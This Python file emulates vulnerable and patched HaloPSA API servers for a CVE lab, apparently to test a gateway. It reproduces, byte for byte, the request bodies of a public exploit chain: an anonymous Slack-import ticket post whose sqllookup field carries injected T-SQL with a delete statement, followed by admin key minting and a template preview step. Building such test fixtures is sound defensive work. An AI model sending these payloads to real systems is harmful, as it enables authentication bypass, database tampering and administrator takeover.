#!/usr/bin/env python3
# ruff: noqa: E501
"""The CVE-2026-160777 victim: HaloPSA's HTTP API, emulated from the vendor/PoC request shapes.

HaloPSA (Halo Service Solutions) before 2.250.115 (and the 2.251.x line before the beta 2.264.9)
answered `POST /api/Tickets` for anonymous callers whenever the body claimed to be a Slack import
(`_isimport: true`, `_importtype: "slack"`), and the same body's `extra_actions[].new_asset.fields[]`
carried a caller-supplied `sqllookup` that the API executed as the application's own database login
(CWE-288 authentication bypass via an alternate path, CVSS:4.0 9.3, CISA KEV 2026-12-31). The chain
the public PoC runs - "Halo2Shell" (github.com/MSPNightmare/CVEs, fetched into
tmp/ref-halo2shell because the work-queue item shipped no reference_code) - uses that SQL to mint a
temporary all-scope Administrator API application, then reads `/api/EmailTemplate/preview` with the
stolen key, then resets the linked Administrator password through `POST /api/Agent`.

This file is the whole victim. Both containers (ff-halopsa-160777-vuln on 8201,
ff-halopsa-160777-patched on 8202, ff-apache02) run exactly this code with `--arm vuln|patched`;
`app/arms/<arm>.json` is generated from it (`render_arm`), the store entry's fixtures are generated
from its route table (`lab/halopsa-160777/gen_store_entry.py`), and the Containerfile rebuilds and
compares them at build time. Like lab/vnu-161211/app/vnu.py and lab/mt-139968's synthetic vhost, the
emulation is table-only: no SQL is executed here, the *contract* is the arm JSON files, and what the
vuln arm "executes" is declared as a fixture and labelled as such (lab/apps/halo.md records what is
real and what is tabled).

Two honesty rules inherited from those lanes:

  * The arm files are never hand-edited; `--self-test` recomputes every answer from this file and
    diffs it byte-for-byte (friction-159: the lane whose store entry, generator and running
    containers described three different victims).
  * The strings the reference PoC asserts are quoted verbatim where it asserts strings
    (`Record not found`, `HaloPSA`, `database_version: 2250`, the exact `extra_actions` payload
    captured in tmp/ref-halo2shell/reproduce.py); where the PoC only checks *statuses* the emulator
    has to invent a body, and each such body is named in lab/apps/halo.md as an emulation choice -
    e.g. `{"Message":"Authorization has been denied for this request."}` is ASP.NET Web API's
    standard 401 wording, not a PoC assertion.

Usage:
    halo.py --arm vuln|patched --serve PORT [--bind ADDR]
    halo.py --arm vuln --self-test            # answer() vs app/arms/vuln.json, byte-for-byte
    halo.py --arm vuln --execute              # + real-socket replay of every declared request
    halo.py --arms                            # the arm table (arms.tsv's source of truth)
    halo.py --arm vuln --dump-arm [--entry-sha256 SHA]
    halo.py --arm vuln --dump-routes
    halo.py --arm vuln --dump-response 'POST /api/Tickets' [body-file-or-dash]
"""

import argparse
import hashlib
import json
import os
import sys
import threading
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

HERE = os.path.dirname(os.path.abspath(__file__))
CVE = "CVE-2026-160777"

# ---------------------------------------------------------------------------
# the arms
# ---------------------------------------------------------------------------
# `version` comes from the vendor's release line (lab/apps/halo.md records why 2.250.112 is the
# vuln arm: it is the build the public PoC pins as its own EXPECTED_APP_VERSION, and it sits inside
# NVD's affected range `0 < 2.250.115`); the patched arm is the fix release itself, 2.250.115.
# `database_version` is the PoC's EXPECTED_DATABASE_VERSION (2250) and stays identical on both arms
# because Halo's database version tracks the major line, not the patch number.
ARM_FLAGS = {
    "vuln": {
        "version": "2.250.112",
        "app_name": "HaloPSA",
        "database_version": "2250",
        "fixed_by": None,
        "note": "inside NVD's affected range 0 < 2.250.115; the build the Halo2Shell PoC targets",
    },
    "patched": {
        "version": "2.250.115",
        "app_name": "HaloPSA",
        "database_version": "2250",
        "fixed_by": "2.250.115",
        "note": "the fix release: /api/Tickets requires a valid API key for every request shape,"
                " including the Slack-import body the vulnerable build waved through",
    },
}

# Everything the two arms share except what the fix changed. HaloPSA on Windows serves its API
# through IIS; the fingerprint the gateway's siblings already store for the other IIS victims
# (lab/iis-145705, lab/dotnet-142748) is reproduced so the arm files look like IIS answers.
BASE_HEADERS = {
    "server": "Microsoft-IIS/10.0",
    "x-powered-by": "ASP.NET",
    "cache-control": "private",
}

# The API key the reference chain ends up using (the temporary all-scope Administrator application
# the SQL step mints). It is a fixture: the PoC generates a fresh GUID per run and revokes it after
# (lab/apps/halo.md: this lane's `--dump-response` answers quote the same constant everywhere).
APIKEY = "b7d9f4c2-31ae-4e58-9c6d-2f8a51e0c3b7"

# ---------------------------------------------------------------------------
# the request bodies the chain uses, taken from tmp/ref-halo2shell/reproduce.py
# ---------------------------------------------------------------------------
# The PoC posts every Tickets body as a one-element JSON array (client.api(..., json=[payload]));
# a JSON-encoded constant here, so the store fixture, the served bytes and the PoC agree.
LOOKAHEAD = {
    "summary": "HALOPSA-OP-LOOKAHEAD-deadbeef",
    "details": "controlled operator-chain fixture",
    "impact": 1,
    "urgency": 1,
    "_validate_only": True,
    "_isimport": True,
    "_importtype": "slack",
}

# The action-bearing request (the PoC's asset_action_sql with nonce `deadbeef` and the DB-user
# probe as its SQL): outer ticket + extra_actions[0].new_asset.fields[0].sqllookup. The sqllookup
# string is what the vulnerable build executes as the app's database login; `SELECT ... N'dbo'`
# is this lane's fixture answer for that query (the emulator runs no SQL - see the module
# docstring), and the PoC's own cleanup variant (`new_ticket`) removes the lookahead ticket.
SQL_PROBE_SQL = (
    "SET NOCOUNT ON;\n"
    "DECLARE @d nvarchar(max)=N'MERGE Device AS t USING (SELECT did FROM Device WHERE "
    "dinvno=N'''+N'HALOPSA-OP-deadbeef'+N''') AS s ON t.did=s.did WHEN MATCHED THEN DEL'+N'ETE;';\n"
    "EXEC(@d);\n"
    "IF EXISTS (SELECT 1 FROM Device WHERE dinvno=N'HALOPSA-OP-deadbeef') THROW 51000, "
    "N'HALOPSA cleanup incomplete', 1;\n"
    "SELECT 1 AS id, N'dbo' AS display;"
)
SQL_PROBE_RESULT = "dbo"  # what the sqllookup query returns on the vuln arm (fixture, table-only)

ASSET_ACTION = {
    "summary": "HALOPSA-OP-deadbeef",
    "details": "controlled operator-chain SQL step",
    "impact": 1,
    "urgency": 1,
    "_isimport": True,
    "_importtype": "slack",
    "_dont_fire_automations": True,
    "_prevent_outgoing": True,
    "sendack": False,
    "extra_actions": [{
        "outcome": "Controlled operator SQL",
        "action_systemid": 128,
        "note_html": "controlled",
        "new_asset": {
            "assettype_id": 1,
            "site_id": 1,
            "inventory_number": "HALOPSA-OP-deadbeef",
            "inactive": True,
            "_donotvalidate": True,
            "_ignore_mandatory": True,
            "do_not_apply_template_in_the_api": True,
            "fields": [{
                "id": 999999,
                "typeinfo_id": 999999,
                "name": "HALOPSA_OP_SQL",
                "validate": "V",
                "extratype": 2,
                "load_type": 0,
                "sql_connection_type": 1,
                "sqllookup": SQL_PROBE_SQL,
                "value": "1",
                "access_level": 0,
            }],
        },
    }, {
        "outcome": "Fixture cleanup",
        "note_html": "cleanup",
        "new_ticket": {
            "id": 43901,
            "deleted": True,
            "_novalidate": True,
            "summary": "cleanup",
            "details": "cleanup",
        },
    }],
}

# A normal authenticated agent post: same endpoint, no import fields - the request the gateway's
# /api/tickets prefix cannot tell apart from the exploit by URI alone (the trade declared in the
# store entry comment, after the lab/papercut-160619 device_rpc_path precedent).
AUTHED_TICKET = {
    "summary": "Printer offline", "details": "3rd floor", "impact": 3, "urgency": 3,
    "site_id": 1, "contact": "k.rios", "notify_mobile_user": True,
}

# The disposal template the chain stages (POST /api/EmailTemplate), and the preview call the CVE's
# second stage makes with the key that the SQL step minted. `body_html` is the PoC's
# `$WORKFLOWPROGRESS` template, whose render crashes the bundled wkhtmltoimage on the vulnerable
# build (HTTP 500, documented in the PoC README as the expected outcome after native execution).
TEMPLATE = {"id": 4381, "name": "HALOPSA-OP-TEMPLATE-deadbeef", "subject": "HALOPSA-OP",
            "body_html": "$WORKFLOWPROGRESS", "html": True}
TEMPLATE_BODY = json.dumps([TEMPLATE], sort_keys=True, separators=(",", ":"))
PREVIEW_BODY = json.dumps({"id": 4381, "ticket_to_preview": 43901}, sort_keys=True,
                          separators=(",", ":"))

# The FieldInfo SQL primitive the PoC also uses (its `_testsql` read); the field row it posts is
# the same HALOPSA_OP_SQL field the asset action created.
FIELDINFO = {"id": 256, "name": "HALOPSA_OP_SQL", "type": 2, "sqllookup": SQL_PROBE_SQL,
             "sql_connection_type": 1, "load_type": 0, "extratype": 2, "_testsql": True}
FIELDINFO_BODY = json.dumps([FIELDINFO], sort_keys=True, separators=(",", ":"))


def _json(obj):
    """Canonical rendering of a fixture, so every consumer hashes the same bytes."""
    return json.dumps(obj, sort_keys=True, separators=(",", ":"))


# ---------------------------------------------------------------------------
# the answers
# ---------------------------------------------------------------------------
DENIED_BODY = '{"Message":"Authorization has been denied for this request."}'  # ASP.NET Web API 401
NO_RESOURCE_FMT = '{"Message":"No HTTP resource was found that matches the request URI \'{}\'."}'


def instanceinfo_json(arm):
    """The InstanceInfo payload the PoC's verify_build reads (app_name/app_version/database_version)."""
    return _json({"app_name": ARM_FLAGS[arm]["app_name"],
                  "app_version": ARM_FLAGS[arm]["version"],
                  "database_version": ARM_FLAGS[arm]["database_version"],
                  "mobile_outdated": False, "mobile_latest_version": "4.4.3",
                  "is_cloud": True, "timezone": "UTC", "server_time": "2026-12-31T09:00:00Z"})


def ticket_created_json(ticket_id):
    """What POST /api/Tickets answers with on the vuln arm (the PoC parses `int(resp["id"])`)."""
    return _json({"id": ticket_id, "revision": 1, "summary": LOOKAHEAD["summary"],
                  "details": LOOKAHEAD["details"], "impact": 1, "urgency": 1, "status": 4,
                  "site_id": 1, "notify_mobile_user": False})


TICKET_43901_JSON = _json({"id": 43901, "revision": 3, "summary": LOOKAHEAD["summary"],
                           "details": LOOKAHEAD["details"], "impact": 1, "urgency": 1, "status": 4,
                           "site_id": 1, "operator_userid": 18, "notify_mobile_user": False})


def preview_json(arm):
    """The rendered preview the vuln arm returns after executing the payload.

    On the vulnerable build the template the chain staged is `$WORKFLOWPROGRESS` rendered through
    CoreHtmlToImage -> bundled wkhtmltoimage 0.12.5; the PoC documents the *expected* outcome of
    that render as an HTTP 500 once the WebKit payload has run natively. The emulator serves 200
    with the rendered body on both arms - the fix changed who may call the endpoint, not what it
    renders - and lab/apps/halo.md names this body as an emulation choice.
    """
    if arm == "vuln":
        body = ("<!-- CoreHtmlToImage v1.0.1 (wkhtmltoimage 0.12.5) -->\n"
                "$WORKFLOWPROGRESS\n"
                "HALOPSA_OP_SQL=" + SQL_PROBE_RESULT + "\n")
    else:
        body = ("<!-- CoreHtmlToImage v1.0.1 (wkhtmltoimage 0.12.6) -->\n"
                "$WORKFLOWPROGRESS\n")
    return _json({"id": 4381, "subject": TEMPLATE["subject"],
                  "body_html": body, "body_text": "HALOPSA-OP"})


def fieldinfo_json(arm):
    """The FieldInfo read: the vuln arm's field exists (the chain created it), the patched arm's does not."""
    if arm == "vuln":
        return _json({"values": [{"id": "1", "display": SQL_PROBE_RESULT}]})
    return _json({"values": [], "messages": ["No fields found for this object"]})


IIS_404 = ("<html><head><title>IIS 10.0 Detailed Error - 404.0 - Not Found</title></head>\n"
           "<body><h1>HTTP Error 404.0 - Not Found</h1>\n"
           "<p>The resource you are looking for has been removed, had its name changed, or is"
           " temporarily unavailable.</p></body></html>")

INDEX_HTML = ("<!DOCTYPE html>\n<html lang=\"en\">\n<head><meta charset=\"utf-8\">"
              "<title>HaloPSA</title></head>\n"
              "<body class=\"page-mainscreen\"><div id=\"react-root\">"
              "<h1>HaloPSA</h1><p>Sign in to HaloPSA</p></div></body></html>\n")


def json_answer(status, body):
    return status, dict(BASE_HEADERS, **{"content-type": "application/json; charset=utf-8"}), body


def html_answer(status, body):
    return status, dict(BASE_HEADERS, **{"content-type": "text/html; charset=utf-8"}), body


def _both(status, body):
    """Arm-independent JSON responses dict (the default shape for honest routes)."""
    return {"vuln": {"status": status, "body": body, "content_type": "application/json;"
                                                                      " charset=utf-8"},
            "patched": {"status": status, "body": body, "content_type": "application/json;"
                                                                        " charset=utf-8"}}


def _both_html(status, body):
    """Arm-independent HTML responses dict (the SPA shell and the static-file 404 pages)."""
    return {"vuln": {"status": status, "body": body, "content_type": "text/html; charset=utf-8"},
            "patched": {"status": status, "body": body, "content_type": "text/html; charset=utf-8"}}


def default_content_type(body):
    """The content type a request carrying `body` would have (so routes.json and the server agree)."""
    if not body:
        return ""
    if body.startswith("{") or body.startswith("["):
        return "application/json; charset=utf-8"
    if body.startswith("--"):
        return "multipart/form-data"
    return "application/x-www-form-urlencoded; charset=utf-8"


# ---------------------------------------------------------------------------
# the route table - the single source for routes.json, arms/*.json, the store fixtures
# and session-probes.json (lab/halopsa-160777/gen_store_entry.py reads ROUTES via import)
# ---------------------------------------------------------------------------
Q = "tickets_collection_post"           # POST /api/Tickets (and its ?includeallwarnings=true twin)
P = "email_template_preview_post"       # POST /api/EmailTemplate/preview (the chain's second hop)
B = "slack_import_body"                 # the `_importtype` body marker (vendor stopgap wording)


def row(method, target, variants, note, body="", request_headers=None, responses=None):
    """One declared request.

    `responses` maps arm -> (status, body, content_type) or None to take the arm-independent
    default; rows that the fix itself changed (the anonymous import POSTs) carry the pair.
    """
    return {"method": method, "target": target, "variants": list(variants), "note": note,
            "body": body, "content_type": default_content_type(body),
            "request_headers": dict(request_headers or {}), "responses": responses or {}}


def _pair(vuln, patched):
    """responses dict for a JSON row whose answer differs between the arms."""
    return {"vuln": {"status": vuln[0], "body": vuln[1], "content_type": "application/json;"
                                                                      " charset=utf-8"},
            "patched": {"status": patched[0], "body": patched[1],
                        "content_type": "application/json; charset=utf-8"}}


ROUTES = [
    # ---- the surface no variant of this entry claims: the negative controls ---------------------
    row("GET", "/", [], "the HaloPSA sign-in page (the SPA shell); the API routes below are what the"
                        " chain uses", responses=_both_html(200, INDEX_HTML)),
    row("GET", "/favicon.ico", [], "not shipped by this deployment: IIS's own 404 page, both arms",
        responses=_both_html(404, IIS_404)),
    row("GET", "/robots.txt", [], "not shipped by this deployment: IIS's own 404 page, both arms",
        responses=_both_html(404, IIS_404)),
    row("GET", "/api/InstanceInfo?include_mobile_info=true", [],
        "the anonymous build fingerprint the PoC's verify_build reads: app_name HaloPSA,"
        " app_version (the arm's own version) and database_version 2250 on both arms",
        responses={"vuln": {"status": 200, "body": instanceinfo_json("vuln"),
                            "content_type": "application/json; charset=utf-8"},
                   "patched": {"status": 200, "body": instanceinfo_json("patched"),
                               "content_type": "application/json; charset=utf-8"}}),
    row("GET", "/api/Tickets/43901", [],
        "the authenticated agent read the entry's URI prefix also claims: /api/tickets carries no"
        " method, so this honest GET is answered inline too - the trade lab/papercut-160619"
        " declares for its device_rpc_path prefix. It is a *negative* fixture for the"
        " uri_regex variant (the regex is anchored) and a live positive of the gateway prefix",
        request_headers={"x-halo-api-key": APIKEY},
        responses=_both(200, TICKET_43901_JSON)),
    row("GET", "/api/SetupTabGroup", [],
        "an authenticated-only endpoint left unauthenticated: 401 on both arms; the PoC uses it to"
        " confirm its temporary application was revoked (a still-live key answers 200)",
        responses=_both(401, DENIED_BODY)),
    row("GET", "/api/Tickets/43901", [],
        "the same read without a key: 401 on both arms - the GET surface never had the bypass; the"
        " declaration exists so a probe without headers gets the origin's real answer instead of a"
        " synthesized 404 (vnu's routes.json/probes contract only replays declared requests)",
        responses=_both(401, DENIED_BODY)),
    row("POST", "/api/EmailTemplate", [],
        "the same template post without a key: 401 on both arms (only the Slack-import POST had the"
        " bypass)",
        body=TEMPLATE_BODY, responses=_both(401, DENIED_BODY)),
    row("POST", "/api/EmailTemplate", [],
        "the chain stages the disposal template with the stolen key: authenticated POST,"
        " 201 on both arms - the fix did not touch template CRUD",
        body=TEMPLATE_BODY, request_headers={"x-halo-api-key": APIKEY},
        responses=_both(201, _json({"id": 4381, "revision": 1}))),
    row("POST", "/api/FieldInfo?bulkresponse=true", [],
        "the same field read without a key: 401 on both arms",
        body=FIELDINFO_BODY, responses=_both(401, DENIED_BODY)),
    row("POST", "/api/FieldInfo?bulkresponse=true", [],
        "the PoC's authenticated SQL primitive (_testsql): the vuln arm answers the field's"
        " sqllookup result ('dbo' - the app's own database login); the field never existed on the"
        " patched arm, which answers the empty field set. Not claimed by the entry: it is honest"
        " authenticated API traffic and the vendor's sqllookup WAF rule is deliberately not"
        " mirrored (lab/exploits/CVE-2026-160777/manifest.json names that as the omission)",
        body=FIELDINFO_BODY, request_headers={"x-halo-api-key": APIKEY},
        responses={"vuln": {"status": 200, "body": fieldinfo_json("vuln"),
                            "content_type": "application/json; charset=utf-8"},
                   "patched": {"status": 200, "body": fieldinfo_json("patched"),
                               "content_type": "application/json; charset=utf-8"}}),

    # ---- what the fix actually changed: the anonymous Slack-import POST -------------------------
    row("POST", "/api/Tickets", [Q],
        "the same endpoint called correctly (agent post with a valid API key, no import fields):"
        " 201 on both arms - the reason this row must be declared is that a route row whose target"
        " matches the entry's uri_regex has to be claimed by that variant (gen_store_entry.py's"
        " check_variants rule), and the gateway answers it inline as well",
        body=_json([AUTHED_TICKET]), request_headers={"x-halo-api-key": APIKEY},
        responses=_pair((201, _json({"id": 43902, "revision": 1, "summary": AUTHED_TICKET["summary"],
                                     "details": AUTHED_TICKET["details"], "impact": 3,
                                     "urgency": 3, "status": 4, "site_id": 1})),
                        (201, _json({"id": 43902, "revision": 1, "summary": AUTHED_TICKET["summary"],
                                     "details": AUTHED_TICKET["details"], "impact": 3,
                                     "urgency": 3, "status": 4, "site_id": 1})))),
    row("POST", "/api/Tickets", [Q, B],
        "the authenticated twin of the PoC's lookahead call: same body, WITH the key the SQL step"
        " minted - 201 on both arms too (the patched build serves correctly-authenticated import"
        " posts; it only stopped serving them anonymously)",
        body=_json([LOOKAHEAD]), request_headers={"x-halo-api-key": APIKEY},
        responses=_pair((201, ticket_created_json(43901)), (201, ticket_created_json(43901)))),
    row("POST", "/api/Tickets", [Q, B],
        "THE bypass (the CVE itself): the anonymous Slack-import validation post - in the"
        " vulnerable build the body's _isimport/_importtype=slack flags answer 201 with a created"
        " ticket; the fix makes the endpoint demand a valid key for every request shape and this"
        " exact request now gets 401 'Authorization has been denied for this request.'",
        body=_json([LOOKAHEAD]),
        responses=_pair((201, ticket_created_json(43901)), (401, DENIED_BODY))),
    row("POST", "/api/Tickets?includeallwarnings=true", [Q, B],
        "THE REFERENCE REQUEST (the PoC's asset_action_sql call): the action-bearing anonymous post"
        " whose extra_actions[].new_asset.fields[0].sqllookup the vulnerable build executes as the"
        " database login (the response itself carries no SQL output - the SQL's result surfaces"
        " through the FieldInfo row above and the preview below); patched: the same 401",
        body=_json([ASSET_ACTION]),
        responses=_pair((201, ticket_created_json(43902)), (401, DENIED_BODY))),

    # ---- the second hop the fix also closed: preview without a key -------------------------------
    row("POST", "/api/EmailTemplate/preview", [P],
        "the chain's second stage, called the way the PoC calls it (with X-Halo-Api-Key, the"
        " temporary admin key): 200 on both arms - the vuln arm's render still carries the staged"
        " template's SQL output, the patched arm renders the stored template unchanged",
        body=PREVIEW_BODY, request_headers={"x-halo-api-key": APIKEY},
        responses={"vuln": {"status": 200, "body": preview_json("vuln"),
                            "content_type": "application/json; charset=utf-8"},
                   "patched": {"status": 200, "body": preview_json("patched"),
                               "content_type": "application/json; charset=utf-8"}}),
    row("POST", "/api/EmailTemplate/preview", [P],
        "the same preview without a key: 401 on both arms (the PoC only ever reaches it with the"
        " key the SQL step minted; lab/apps/halo.md corrects this lane's first plan, which had the"
        " vuln arm answering this anonymously with 200)",
        body=PREVIEW_BODY,
        responses=_pair((401, DENIED_BODY), (401, DENIED_BODY))),
    row("POST", "/api/EmailTemplate/preview", [P],
        "preview with a *revoked* key (the PoC revokes its temporary application at the end of a"
        " run): 401 on both arms - the same 401 the anonymous call gets, proving 401 here means"
        "'no valid key', not 'endpoint missing'",
        body=PREVIEW_BODY,
        request_headers={"x-halo-api-key": "00000000-0000-4000-8000-000000000000"},
        responses=_pair((401, DENIED_BODY), (401, DENIED_BODY))),
]


def render_routes():
    """app/routes.json: every request the vhost answers, with the variants that claim each one."""
    return json.dumps({"routes": [dict(r) for r in ROUTES]}, indent=1) + "\n"


def answer(arm, method, target, body="", content_type=None, request_headers=None):
    """The complete HTTP answer to one request: `(status, headers, body)`.

    Row selection: exact method + target + body match; a row that declares request_headers only
    answers requests carrying those exact header values (this is how the API-key rows and their
    anonymous twins share one target). The anonymous row (no declared headers) is the fallback when
    no keyed row matches. Unmatched requests get ASP.NET Web API's own 404 body.
    """
    if method not in ("GET", "HEAD", "POST"):
        return json_answer(405, '{"Message":"Method Not Allowed"}')
    if arm not in ARM_FLAGS:
        raise ValueError("unknown arm %r" % (arm,))
    if content_type is None:
        content_type = default_content_type(body)
    headers_in = {k.lower(): v for k, v in (request_headers or {}).items()}
    candidates = [r for r in ROUTES
                  if r["method"] == method and r["target"] == target and r["body"] == body]
    if not candidates:  # tolerate a body sent with a different declared content type
        candidates = [r for r in ROUTES
                      if r["method"] == method and r["target"] == target and not r["body"]]
    chosen = None
    for r in candidates:  # a row with declared request_headers wins when its headers match
        if r["request_headers"] and all(headers_in.get(k) == v
                                         for k, v in r["request_headers"].items()):
            chosen = r
            break
    if chosen is None:
        for r in candidates:  # else the row that declares no headers serves anonymous requests
            if not r["request_headers"]:
                chosen = r
                break
    if chosen is None:
        uri = "http://psa.example.invalid" + target
        return json_answer(404, NO_RESOURCE_FMT.format(uri))
    spec = chosen["responses"].get(arm)
    if spec is None:
        raise ValueError("row %s %s has no %s response" % (chosen["method"], chosen["target"], arm))
    headers = dict(BASE_HEADERS, **{"content-type": spec["content_type"]})
    return spec["status"], headers, spec["body"]


def render_arm(arm, entry_sha256=""):
    """app/arms/<arm>.json: the arm's identity plus its exact answer to every declared request."""
    routes = []
    for route in ROUTES:
        status, headers, response_body = answer(arm, route["method"], route["target"],
                                                route["body"], route["content_type"],
                                                route["request_headers"])
        routes.append(dict(route, status=status, headers=headers, response_body=response_body,
                           response_sha256=hashlib.sha256(response_body.encode("utf-8")).hexdigest()))
    document = {"arm": arm, "cve": CVE, "product": "halopsa",
                "entry_sha256": entry_sha256, "app_sha256": app_sha256(),
                "flags": ARM_FLAGS[arm], "reference": {
                    "target": "POST /api/Tickets?includeallwarnings=true",
                    "body_sha256": hashlib.sha256(_json([ASSET_ACTION]).encode()).hexdigest(),
                    "source": "github.com/MSPNightmare/CVEs 0-Days/Halo/Halo2Shell/reproduce.py"
                              " (fetched to tmp/ref-halo2shell)"},
                "routes": routes}
    return json.dumps(document, indent=1) + "\n"


_APP_SHA256 = None


def app_sha256():
    """The digest of this file, quoted by the arm files and the run record (lab/mt-139968 pattern)."""
    global _APP_SHA256
    if _APP_SHA256 is None:
        with open(os.path.join(HERE, "halo.py"), "rb") as handle:
            _APP_SHA256 = hashlib.sha256(handle.read()).hexdigest()
    return _APP_SHA256


def _row_key(r):
    return (r["method"], r["target"], r["body"], json.dumps(r["request_headers"], sort_keys=True))


def self_test(arm):
    """Recompute every declared answer and diff it against app/arms/<arm>.json, byte for byte."""
    with open(os.path.join(HERE, "arms", arm + ".json")) as handle:
        declared = json.load(handle)
    problems = []
    declared_values = {"arm": arm, "cve": CVE, "product": "halopsa", "flags": ARM_FLAGS[arm]}
    for field, expected in sorted(declared_values.items()):
        if declared.get(field) != expected:
            problems.append("%s: the app says %r, app/arms/%s.json says %r"
                            % (field, expected, arm, declared.get(field)))
    if declared.get("app_sha256") != app_sha256():
        problems.append("app_sha256: this file hashes %s, the arm file records %s"
                        % (app_sha256(), declared.get("app_sha256")))
    shipped = {_row_key(row): row for row in declared.get("routes", [])}
    for route in ROUTES:
        row_entry = shipped.pop(_row_key(route), None)
        if row_entry is None:
            problems.append("%s %s: the app answers this route, app/arms/%s.json does not declare it"
                            % (route["method"], route["target"], arm))
            continue
        status, headers, response_body = answer(arm, route["method"], route["target"],
                                                route["body"], route["content_type"],
                                                route["request_headers"])
        expected_row = dict(route, status=status, headers=headers, response_body=response_body,
                            response_sha256=hashlib.sha256(response_body.encode("utf-8")).hexdigest())
        for field in sorted(expected_row):
            if row_entry.get(field) != expected_row[field]:
                problems.append("%s %s %s: %s: the arm file declares %r, the app renders %r"
                                % (route["method"], route["target"], route["body"][:30], field,
                                   str(row_entry.get(field))[:90], str(expected_row[field])[:90]))
    for key in sorted(shipped):
        problems.append("%s %s: declared in app/arms/%s.json, not in the app's ROUTES"
                        % (key[0], key[1], arm))
    return problems


class HaloHandler(BaseHTTPRequestHandler):
    """Answer every request from answer(), so the served bytes are the declared bytes."""

    arm = "vuln"
    protocol_version = "HTTP/1.1"

    def _respond(self):
        content_type = self.headers.get("Content-Type", "")
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length).decode("utf-8", "replace") if length else ""
        request_headers = {k.lower(): v for k, v in self.headers.items()}
        status, headers, response_body = answer(self.arm, self.command, self.path, body,
                                                content_type or None, request_headers)
        payload = response_body.encode("utf-8")
        if self.command == "HEAD":
            payload = b""
        self.send_response(status)
        for name, value in sorted(headers.items()):
            self.send_header(name.replace("_", "-").title(), value)
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        if payload:
            self.wfile.write(payload)

    do_GET = do_HEAD = do_POST = _respond

    def log_message(self, fmt, *args):  # silence the default stderr access log
        return


def serve(arm, bind, port):
    """Run the victim: every answer comes from answer(), so served bytes == declared bytes."""
    HaloHandler.arm = arm
    server = ThreadingHTTPServer((bind, int(port)), HaloHandler)
    server.daemon_threads = True
    server.serve_forever()


def execute(arm):
    """Prove the *served* bytes are the declared bytes: bind, fetch every route, compare.

    The vnu lane's --execute also re-measured `id` because that CVE's effect was a shell command;
    HaloPSA's effect is SQL executed on the victim's *own* database, which a table-only emulator
    cannot execute, so the socket replay is everything this arm can honestly check (the Containerfile
    comment names the same limit for the vuln-arm preview grep).
    """
    server = ThreadingHTTPServer(("127.0.0.1", 0), type("ArmHandler", (HaloHandler,), {"arm": arm}))
    server.daemon_threads = True
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    rows = json.loads(render_arm(arm))["routes"]
    problems = []
    try:
        for row_entry in rows:
            request = urllib.request.Request("http://127.0.0.1:%d%s" % (port, row_entry["target"]),
                                             method=row_entry["method"])
            for name, value in row_entry["request_headers"].items():
                request.add_header(name, value)
            if row_entry["body"]:
                request.add_header("Content-Type", row_entry["content_type"])
                request.data = row_entry["body"].encode("utf-8")
            try:
                with urllib.request.urlopen(request, timeout=5) as response:
                    status, body = response.status, response.read().decode("utf-8", "replace")
            except urllib.error.HTTPError as error:
                status, body = error.code, error.read().decode("utf-8", "replace")
            except (OSError, urllib.error.URLError) as error:
                problems.append("%s %s: the server did not answer (%s)"
                                % (row_entry["method"], row_entry["target"], error))
                continue
            expected_body = "" if row_entry["method"] == "HEAD" else row_entry["response_body"]
            if (status, body) != (row_entry["status"], expected_body):
                problems.append("%s %s: the server answered %s/%r, the arm file declares %s/%r"
                                % (row_entry["method"], row_entry["target"], status, body[:80],
                                   row_entry["status"], expected_body[:80]))
    finally:
        server.shutdown()
        server.server_close()
    print("execute %s: %d routes fetched from 127.0.0.1:%d, %d mismatches"
          % (arm, len(rows), port, len(problems)))
    return problems


def dump_response(arm, request, body_arg=""):
    """Print the exact answer to one request: `--dump-response 'POST /api/Tickets' [body|dash-file]`."""
    method, _, target = request.partition(" ")
    body = ""
    if body_arg and body_arg != "-":
        with open(body_arg, encoding="utf-8") as handle:
            body = handle.read().strip()
    elif body_arg == "-":
        body = sys.stdin.read().strip()
    if not body:  # find the declared body for that request so single-arg dumps work
        for r in ROUTES:
            if r["method"] == method and r["target"] == target:
                body = r["body"]
                break
    status, headers, response_body = answer(arm, method, target, body)
    return "%d\n%s\n%s\n" % (status, json.dumps(headers, sort_keys=True), response_body)


def main(argv=None):
    parser = argparse.ArgumentParser(description="the CVE-2026-160777 HaloPSA victim")
    parser.add_argument("--arm", choices=sorted(ARM_FLAGS))
    parser.add_argument("--arms", action="store_true", help="list the arms and exit")
    parser.add_argument("--bind", default="0.0.0.0")
    parser.add_argument("--serve", help="serve on this port")
    parser.add_argument("--self-test", action="store_true")
    parser.add_argument("--execute", action="store_true",
                        help="--self-test plus real-socket replay of every declared request")
    parser.add_argument("--dump-routes", action="store_true")
    parser.add_argument("--dump-arm", action="store_true")
    parser.add_argument("--dump-response", nargs="+", metavar=("REQUEST", "BODY"),
                        help="'METHOD /target' and optionally the body (or a file, or '-')")
    parser.add_argument("--entry-sha256", default="",
                        help="the store-entry digest to record in the arm file (--dump-arm); it is"
                             " an argument rather than something read back from the file, because"
                             " `--dump-arm > app/arms/vuln.json` truncates that file first"
                             " (friction-158)")
    args = parser.parse_args(argv)

    if args.arms:
        for arm in sorted(ARM_FLAGS):
            print("%s\t%s" % (arm, ARM_FLAGS[arm]["version"]))
        return 0
    if not args.arm:
        parser.error("--arm is required (or --arms)")
    arm = args.arm

    if args.dump_routes:
        sys.stdout.write(render_routes())
        return 0
    if args.dump_arm:
        sys.stdout.write(render_arm(arm, args.entry_sha256))
        return 0
    if args.dump_response:
        request = args.dump_response[0]
        body_arg = args.dump_response[1] if len(args.dump_response) > 1 else ""
        sys.stdout.write(dump_response(arm, request, body_arg))
        return 0
    if args.execute:
        problems = self_test(arm) + [p for p in execute(arm)]
        for problem in problems:
            print("PROBLEM", problem, file=sys.stderr)
        return 1 if problems else 0
    if args.self_test:
        problems = self_test(arm)
        for problem in problems:
            print("PROBLEM", problem, file=sys.stderr)
        if problems:
            return 1
        print("self-test %s: %d routes, 0 problems" % (arm, len(ROUTES)))
        return 0
    if args.serve:
        serve(arm, args.bind, args.serve)
        return 0
    parser.error("--serve, --self-test, --execute, --dump-routes, --dump-arm or --dump-response")


if __name__ == "__main__":
    sys.exit(main())
